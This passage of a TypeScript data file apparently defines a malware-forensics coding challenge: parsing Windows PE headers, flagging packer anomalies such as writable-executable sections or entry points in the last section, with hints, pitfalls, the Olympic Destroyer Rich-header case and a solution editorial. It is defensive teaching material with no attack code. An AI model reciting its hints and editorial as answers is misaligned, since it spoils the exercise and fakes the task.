        'The optional header starts with its magic, 0x10B for PE32 and 0x20B for PE32+, and AddressOfEntryPoint at offset 16, an RVA (address relative to where the image is loaded). The section table starts right after SizeOfOptionalHeader bytes, whatever that size is, with 40 bytes per section: an 8-byte null-padded name, VirtualSize, VirtualAddress, SizeOfRawData, PointerToRawData and, at offset 36, Characteristics, where 0x20000000 is execute, 0x40000000 read and 0x80000000 write.',
        'Packers compress the real code and add a small stub that unpacks it at run time. That leaves marks: a section with no raw bytes on disk but a large virtual size (UPX0 is the well-known case), sections that are both writable and executable so the stub can write code and then run it, and an entry point in an unusual section. None proves malice, but together they tell you to unpack in a sandbox before trusting any static result.',
      ],
    },
    task: {
      statement: [
        'Write parse_pe(data, now=None) returning a dict with machine ("I386", "AMD64", "ARM64" or "0x%04x"), pe32plus, is_dll, timestamp, compiled (UTC "YYYY-MM-DDTHH:MM:SSZ" or None), entry_point, entry_section (name or None), sections and anomalies.',
        'Each section is {"name", "vaddr", "vsize", "raw_ptr", "raw_size", "perms"} with perms like "R-X". anomalies is a sorted list of: wx-section:<name>, raw-beyond-eof:<name>, entry-outside-sections, entry-not-executable, entry-in-last-section (only when there are 2+ sections) and future-timestamp (stamp > now).',
      ],
      example:
        'MZ ... [0x3C] = 0x80 -> "PE\\0\\0", Machine 0x8664, 2 sections, magic 0x20B, entry 0x1010\n\nparse_pe(data)  ->  {"machine": "AMD64", "pe32plus": True, "is_dll": False, "compiled": "2026-03-05T05:00:00Z",\n                    "entry_point": 0x1010, "entry_section": ".text", ..., "anomalies": []}',
      rules: [
        'Raise ValueError if the file does not start with MZ, e_lfanew points past the end, the signature is not "PE\\0\\0", the optional header or section table runs past the end, or the optional magic is not 0x10B/0x20B.',
        'A section holds the entry point if vaddr <= entry < vaddr + max(vsize, raw_size). An entry point of 0 (common for DLLs) gives no entry anomaly.',
        'raw-beyond-eof when raw_size > 0 and raw_ptr + raw_size > len(data). All fields are little-endian. Standard library only (struct, datetime).',
      ],
    },
    hints: [
      'e_lfanew = struct.unpack_from("<I", data, 0x3C)[0]; check data[e_lfanew:e_lfanew + 4] == b"PE\\0\\0".',
      'struct.unpack_from("<HHIIIHH", data, e_lfanew + 4) gives the seven COFF fields; the optional header starts 20 bytes later and the section table at opt + SizeOfOptionalHeader.',
      'For each section, unpack "<IIII" at off + 8 (VirtualSize, VirtualAddress, SizeOfRawData, PointerToRawData) and "<I" at off + 36 for the flags; build perms from the three bits.',
    ],
    flip: {
      title: 'Common mistakes',
      points: [
        'Assuming the PE header is at a fixed offset or the optional header is always 224 bytes: always follow e_lfanew and SizeOfOptionalHeader.',
        'Treating the TimeDateStamp as truth: it is just four bytes the builder chose, and some toolchains write a hash there instead of a time.',
        'Running the file to "see what it does": static header analysis is the safe first step; anything more belongs in an isolated sandbox.',
      ],
    },
    industry: {
      incidents: [
        {
          name: 'Olympic Destroyer false flag',
          year: '2018',
          text: 'Kaspersky found that the Olympic Destroyer wiper carried a Rich header copied from a Lazarus-linked sample; the header described a Visual Studio 6 build that could not match the binary\'s code, exposing the forgery.',
          url: 'https://securelist.com/the-devils-in-the-rich-header/84348/',
        },
      ],
      tools: ['pefile (Python)', 'PE-bear and CFF Explorer', 'Detect It Easy', 'VirusTotal file details'],
      refs: [
        { label: 'Microsoft Learn: PE Format', url: 'https://learn.microsoft.com/en-us/windows/win32/debug/pe-format' },
        { label: 'Kaspersky Securelist: The devil\'s in the Rich header (2018)', url: 'https://securelist.com/the-devils-in-the-rich-header/84348/' },
        { label: 'MITRE ATT&CK T1027.002 Software Packing', url: 'https://attack.mitre.org/techniques/T1027/002/' },
        { label: 'ired.team: Software packing with UPX (UPX0 raw size 0)', url: 'https://www.ired.team/offensive-security/defense-evasion/t1045-software-packing-upx' },
      ],
    },
    editorial: [
      'Validate as you go, in file order: MZ, e_lfanew in range, the PE signature, the COFF header, the optional header bounds and magic, the section table bounds. Then decode each 40-byte section header, derive permissions from the flag bits and collect per-section anomalies, find the section covering the entry RVA, and add the entry and timestamp checks. Every read is a struct.unpack_from at an offset you have already checked.',
      'The cost is O(number of sections), independent of file size, with O(sections) memory. This is why header triage runs on every file a mail gateway or EDR sees: libraries such as pefile do the same walk and add imports, resources and hashes on top.',
    ],
    terms: ['malware', 'digital-forensics', 'ioc'],
  },
] satisfies Challenge[]
